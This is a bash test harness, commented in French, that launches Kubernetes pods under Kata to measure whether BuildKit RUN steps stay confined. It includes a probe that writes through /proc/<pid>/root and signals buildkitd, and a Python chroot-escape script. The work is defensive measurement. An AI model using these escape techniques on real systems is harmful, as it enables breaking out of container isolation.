#!/usr/bin/env bash
# Buildah sous Kata, suite : confinement d'une étape RUN sous BuildKit sans bac à sable des processus, dans la forme
# qui redonne f5e6bcb0 sans privileged (userns créé par root 0 0 65536, --rootless, --oci-worker-no-process-sandbox).
# Deux constructions par pod, sur des sondes déjà employées :
#   - C : sonde.sh (essai-confinement.sh) sur busybox, plus un essai de signal nul (kill -0) vers buildkitd ;
#   - E : evasion.py (essai-evasion.sh) sur l'image du constructeur rpm (python3) : sortie classique de la racine.
# Le fichier témoin cherché par le pod dans son volume /w fait foi (la racine de BuildKit est sous /w).
# Pods : c5-buildkit-priv (forme du service, privilégié, bac à sable) et c4-buildkit-root (forme d, sans privilège).
# Témoin du chemin /proc/<pid>/root : la sonde lancée directement par le shell de l'espace utilisateur (mêmes droits
# que buildkitd). Prédictions : README.md, section « Confinement de BuildKit sans bac à sable ».
# Demande du propriétaire : « Oui, mesure-le ». Rien n'est signé ni publié ; les pods sont supprimés.
#
# Usage (racine du dépôt) : poc/benchmarks/buildah-kata/essai-buildkit-confinement.sh
set -uo pipefail
export LC_ALL=C
export KUBECONFIG=$HOME/.kube/supply-chain-poc.yaml

here=$(cd "$(dirname "$0")" && pwd)
R=$here/resultats
T=$HOME/.cache/supply-chain-poc/buildah-kata
mkdir -p "$R" "$T"
J=$R/passage-buildkit-confinement.log
NS=builds
REG=sc-stockage.poc.test:5000
BUILDKIT=$REG/amont/moby/buildkit@sha256:ace6811c21334fa502644b9711e0ea48e8539c5c2a843c2325dfb7b987ab260b      # construire-image.signee.yaml
BUSYBOX=$REG/amont/rancher/mirrored-library-busybox@sha256:ad9fa4d07136a83e69a54ef00102f579d04eba431932de3b0f098cc5d5948f9f
MOCK=$REG/builds/builders/mock-rocky9@sha256:70f8c41245321494bb48ebc423514c72659dfb0f6cbeb8f6d797a41ebaf472ae   # base de l'essai d'évasion (python3)
S=$HOME/.cache/supply-chain-poc/08/secrets
P=$HOME/.cache/supply-chain-poc/08/pki
GRAF=https://192.168.161.13:3001
ETIQUETTE=essai-buildah-kata-buildkit-confinement

masque() { sed -u -e "s#$HOME#~#g" -E -e 's#[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}#[adresse masquée]#g'; }
exec > >(masque | tee -a "$J") 2>&1

SONDE='e=${ETIQ:-x}
echo "SONDE id $(id)"
echo "SONDE uid_map $(tr -s " " < /proc/self/uid_map | tr "\n" "/")"
l=""; for n in user pid mnt net ipc uts cgroup; do l="$l $n=$(readlink /proc/self/ns/$n | tr -dc 0-9)"; done; echo "SONDE ns$l"
grep -E "^(CapEff|CapBnd|NoNewPrivs|Seccomp):" /proc/self/status | tr "\t" " " | sed "s/^/SONDE /"
echo "SONDE pids visibles $(ls -d /proc/[0-9]* 2> /dev/null | wc -l)"
for p in /proc/[0-9]*; do echo "SONDE proc ${p#/proc/} $(tr "\0" " " < $p/cmdline 2> /dev/null | cut -c1-70)"; done | head -n 12
acc=non; ecr=non
for p in /proc/[0-9]*; do
  for d in w bk; do
    if [ -d "$p/root/$d" ]; then
      acc="oui ($d par ${p#/proc/})"
      touch "$p/root/$d/sonde-$e" 2> /dev/null && ecr="oui ($d par ${p#/proc/})"
    fi
    [ "$ecr" != non ] && break 2
  done
done
echo "SONDE acces au dossier du constructeur : $acc ; ecriture : $ecr"
mkdir -p /tmp/m; if mount -t tmpfs none /tmp/m 2> /dev/null; then echo "SONDE montage tmpfs : oui"; umount /tmp/m; else echo "SONDE montage tmpfs : non"; fi
busybox nc -w 3 192.168.161.13 5000 < /dev/null > /dev/null 2>&1 && echo "SONDE reseau : ouvert" || echo "SONDE reseau : ferme"
k=""; for q in /proc/[0-9]*; do case "$(tr "\0" " " < $q/cmdline 2> /dev/null)" in buildkitd*) k=${q#/proc/}; break ;; esac; done
if [ -z "$k" ]; then echo "SONDE signal vers buildkitd : introuvable"; elif kill -0 $k 2> /dev/null; then echo "SONDE signal vers buildkitd ($k) : permis (kill -0)"; else echo "SONDE signal vers buildkitd ($k) : refusé (kill -0)"; fi'

EVASION='import os, sys
k = sys.argv[1]
def dire(m):
    print("EVASION %s %s" % (k, m), flush=True)
avant = sorted(os.listdir("/"))
dire("racine avant : %s" % avant)
try:
    os.makedirs("/tmp/ev", exist_ok=True)
    fd = os.open("/", os.O_RDONLY)
    os.chroot("/tmp/ev")
    os.fchdir(fd)
    for _ in range(64):
        os.chdir("..")
    os.chroot(".")
    apres = sorted(os.listdir("/"))
    dire("chroot fait ; racine après : %s ; changée : %s" % (apres, "oui" if apres != avant else "non"))
except Exception as e:
    dire("échec de la technique : %r" % (e,))
for d in ("w", "bk"):
    if os.path.isdir("/" + d):
        try:
            with open("/%s/sonde-evasion-%s" % (d, k), "w") as f:
                f.write("x")
            dire("écriture dans /%s : faite (le pod dira si c est son volume)" % d)
        except Exception as e:
            dire("écriture dans /%s : refusée %r" % (d, e))
    else:
        dire("/%s : absent" % d)'

CF_C='ARG BASE
FROM ${BASE}
ARG ETIQ
COPY sonde.sh /sonde.sh
RUN ETIQ=$ETIQ sh /sonde.sh'
CF_E='ARG BASE
FROM ${BASE}
ARG ETIQ
COPY evasion.py /evasion.py
RUN python3 -I /evasion.py "$ETIQ"'

# construire.sh <etiquette> [options de buildkitd] : un démon, deux constructions (C puis E), témoins relevés.
CONSTRUIRE='k=$1; shift
r=/w/run-$k; b=/w/bk-$k; mkdir -p $r $b
rm -f /w/sonde-C$k /w/sonde-evasion-E$k
buildkitd --config /w/buildkitd.toml --oci-worker-snapshotter=native --addr unix://$r/bk.sock --root $b "$@" > /w/bkd-$k.log 2>&1 &
p=$!
ok=0; for i in $(seq 30); do buildctl --addr unix://$r/bk.sock debug workers > /dev/null 2>&1 && { ok=1; break; }; sleep 1; done
[ $ok = 1 ] || { echo "RESULTAT [$k] démon non prêt"; tail -n 20 /w/bkd-$k.log | sed "s/^/  bkd | /"; kill $p 2> /dev/null; exit 0; }
echo "[$k] démon prêt (pid $p) ; options : $* ; $(buildctl --addr unix://$r/bk.sock debug workers -v 2>/dev/null | grep -o "process-mode:.*" | tr -d "\t" | head -n 1)"
for c in C E; do
  case $c in C) base=$BUSYBOX ;; E) base=$MOCK ;; esac
  buildctl --addr unix://$r/bk.sock build --frontend dockerfile.v0 --no-cache --progress=plain \
    --local context=/w/ctx-$c --local dockerfile=/w/ctx-$c --opt filename=Containerfile \
    --opt build-arg:BASE="$base" --opt build-arg:ETIQ=$c$k > /w/b-$c$k.out 2>&1; x=$?
  echo "RESULTAT [$c$k] build code=$x"
  grep -E "(SONDE|EVASION) " /w/b-$c$k.out | grep -v -E "RUN (ETIQ|python3)" | sed "s/^/  /"
  [ $x = 0 ] || { grep -E "ERROR|error" /w/b-$c$k.out | tail -n 4 | sed "s/^/  | /"; tail -n 4 /w/bkd-$k.log | sed "s/^/  bkd | /"; }
done
[ -e /w/sonde-C$k ] && echo "RESULTAT [C$k] témoin /proc/<pid>/root dans le /w du pod : PRÉSENT" || echo "RESULTAT [C$k] témoin /proc/<pid>/root dans le /w du pod : absent"
[ -e /w/sonde-evasion-E$k ] && echo "RESULTAT [E$k] témoin de sortie de la racine dans le /w du pod : PRÉSENT" || echo "RESULTAT [E$k] témoin de sortie de la racine dans le /w du pod : absent"
kill $p 2> /dev/null; wait $p 2> /dev/null; rm -rf $b'

USERNS_K='l=""; for n in user pid mnt net ipc uts cgroup; do l="$l $n=$(readlink /proc/self/ns/$n | tr -dc 0-9)"; done
echo "[userns] uid $(id -u) ; uid_map $(tr -s " " < /proc/self/uid_map | tr "\n" "/") ; ns$l"
grep -E "^CapEff:" /proc/self/status | sed "s/^/[userns] /"
# Témoin du chemin /proc/<pid>/root : la sonde lancée ici, avec les droits de buildkitd.
rm -f /w/sonde-temoin; ETIQ=temoin sh /w/ctx-C/sonde.sh 2>&1 | grep -E "acces|signal" | sed "s/^/  /"
[ -e /w/sonde-temoin ] && echo "RESULTAT [temoin] sonde lancée par le shell de l espace utilisateur : témoin PRÉSENT" || echo "RESULTAT [temoin] sonde lancée par le shell de l espace utilisateur : témoin absent"
sh /w/construire.sh K --rootless --oci-worker-no-process-sandbox'

MESURE='set -u
echo "debut $(date -u +%H:%M:%S)"
grep -E "^(CapEff|NoNewPrivs|Seccomp):" /proc/self/status
l=""; for n in user pid mnt net ipc uts cgroup; do l="$l $n=$(readlink /proc/self/ns/$n | tr -dc 0-9)"; done; echo "pod : ns$l"
mkdir -p /w/ctx-C /w/ctx-E
printf "%s\n" "$SONDE" > /w/ctx-C/sonde.sh; printf "%s\n" "$CF_C" > /w/ctx-C/Containerfile
printf "%s\n" "$EVASION" > /w/ctx-E/evasion.py; printf "%s\n" "$CF_E" > /w/ctx-E/Containerfile
printf "%s\n" "$CONSTRUIRE" > /w/construire.sh
printf "%s\n" "$USERNS_K" > /w/userns.sh
printf "[registry.\"sc-stockage.poc.test:5000\"]\n  ca = [\"/ca/ca.crt\"]\n" > /w/buildkitd.toml
if [ "$USERNS" = 0 ]; then
  sh /w/construire.sh A
else
  mkfifo -m 0644 /w/go
  unshare -U -m sh -c "read x < /w/go; exec sh /w/userns.sh" &
  p=$!
  moi=$(readlink /proc/self/ns/user)
  for k in $(seq 50); do [ "$(readlink /proc/$p/ns/user 2>/dev/null)" != "$moi" ] && break; sleep 0.1; done
  if [ "$(readlink /proc/$p/ns/user 2>/dev/null)" != "$moi" ] && kill -0 $p 2>/dev/null; then
    echo "0 0 65536" > /proc/$p/uid_map; u=$?
    echo "0 0 65536" > /proc/$p/gid_map; g=$?
    echo "RESULTAT [userns] correspondances uid_map code=$u gid_map code=$g"
    echo > /w/go
    wait $p; echo "RESULTAT [userns] code=$?"
  else
    wait $p; echo "RESULTAT [userns] unshare code=$? (aucun nouvel espace utilisateur)"
  fi
fi
echo "fin $(date -u +%H:%M:%S)"'

pod_json() { # nom contexte-json userns
  jq -n --arg n "$1" --argjson sc "$2" --arg u "$3" --arg i "$BUILDKIT" --arg s "$MESURE" --arg e "$ETIQUETTE" \
    --arg so "$SONDE" --arg ev "$EVASION" --arg cfc "$CF_C" --arg cfe "$CF_E" --arg co "$CONSTRUIRE" --arg us "$USERNS_K" \
    --arg bb "$BUSYBOX" --arg mk "$MOCK" '
    {apiVersion: "v1", kind: "Pod", metadata: {name: $n, namespace: "builds", labels: {"app.kubernetes.io/name": $e}},
     spec: {restartPolicy: "Never", serviceAccountName: "build", automountServiceAccountToken: false, enableServiceLinks: false,
       terminationGracePeriodSeconds: 5, runtimeClassName: "kata", nodeSelector: {zone: "build"},
       tolerations: [{key: "zone", operator: "Equal", value: "build", effect: "NoSchedule"}],
       volumes: [{name: "w", emptyDir: {medium: "Memory", sizeLimit: "3Gi"}}, {name: "ca", configMap: {name: "ca-poc"}}],
       containers: [{name: "essai", image: $i, command: ["sh", "-c", $s],
         env: [{name: "SONDE", value: $so}, {name: "EVASION", value: $ev}, {name: "CF_C", value: $cfc}, {name: "CF_E", value: $cfe},
               {name: "CONSTRUIRE", value: $co}, {name: "USERNS_K", value: $us}, {name: "USERNS", value: $u},
               {name: "BUSYBOX", value: $bb}, {name: "MOCK", value: $mk}],
         securityContext: $sc,
         volumeMounts: [{name: "w", mountPath: "/w"}, {name: "ca", mountPath: "/ca", readOnly: true}],
         resources: {requests: {cpu: "100m", memory: "256Mi"}, limits: {cpu: "2", memory: "5Gi"}}}]}}' > "$T/$1.json"
}

ROOT='{"runAsUser":0,"runAsGroup":0,"runAsNonRoot":false'
pod_json c5-buildkit-priv "$ROOT,\"privileged\":true,\"allowPrivilegeEscalation\":true}" 0
pod_json c4-buildkit-root "$ROOT,\"privileged\":false,\"allowPrivilegeEscalation\":true}" 1
PODS=(c5-buildkit-priv c4-buildkit-root)

actifs() { kubectl get pipelineruns -n $NS -o json | jq '[.items[] | select(.status.completionTime == null)] | length'; }

echo "=== passage du $(date -u +%FT%TZ)"
for p in "${PODS[@]}"; do
  if kubectl create --dry-run=server -f "$T/$p.json" > "$T/$p.dryrun" 2>&1; then echo "OK   admission (dry-run) $p"
  else echo "KO   admission (dry-run) $p : $(tail -n 2 "$T/$p.dryrun" | tr '\n' ' ')"; fi
done
for p in "${PODS[@]}"; do
  n=$(actifs)
  [ "$n" = 0 ] || { echo "KO   $n PipelineRun(s) actif(s) dans builds avant $p : arrêt"; break; }
  echo "--- $p : aucun PipelineRun actif ; contexte $(jq -c '.spec.containers[0].securityContext' "$T/$p.json")"
  kubectl delete pod -n $NS "$p" --ignore-not-found --wait=true > /dev/null
  d=$(date -u +%T)
  kubectl create -f "$T/$p.json" > /dev/null 2>"$T/$p.create" || { echo "KO   création de $p : $(tr '\n' ' ' < "$T/$p.create")"; continue; }
  ph=""; att=""
  for k in $(seq 450); do
    ph=$(kubectl get pod -n $NS "$p" -o jsonpath='{.status.phase}')
    case "$ph" in Succeeded|Failed) break ;; esac
    att=$(kubectl get pod -n $NS "$p" -o jsonpath='{.status.containerStatuses[0].state.waiting.reason}')
    case "$att" in ErrImagePull|ImagePullBackOff|CreateContainerError|CreateContainerConfigError|RunContainerError) break ;; esac
    sleep 2
  done
  echo "$p : phase $ph${att:+, attente $att}, début $d, fin $(date -u +%T)"
  kubectl logs -n $NS "$p" > "$R/$p.log" 2>&1
  sed 's/^/     /' "$R/$p.log" | cut -c1-600
  kubectl delete pod -n $NS "$p" --ignore-not-found --wait=false > /dev/null
done

sleep 60
t=$(date -u +%s)000
q='sum(count_over_time({espace="builds", pod=~"c[45]-buildkit-.*"}[1h]))'
body=$(jq -nc --arg q "$q" --arg t "$t" '{from:$t,to:$t,queries:[{refId:"A",datasource:{uid:"loki"},expr:$q,queryType:"instant",maxLines:1}]}')
l=$(printf 'user = "auditeur:%s"\n' "$(cat "$S/grafana-auditeur.password")" \
  | curl -sS -K - --max-time 30 --cacert "$P/ca-poc.crt" -H 'Content-Type: application/json' -X POST "$GRAF/api/ds/query" -d "$body" 2>/dev/null \
  | jq -r '[.results.A.frames[]?.data.values[1][0]?] | map(select(. != null)) | if length == 0 then "0" else (add | tostring) end' 2>/dev/null || echo illisible)
echo "Loki : $l lignes des pods c4 et c5 dans builds sur la dernière heure ; journaux locaux : $(cat "$R"/c[45]-buildkit-*.log 2>/dev/null | wc -l) lignes"
echo "=== fin du passage $(date -u +%FT%TZ)"
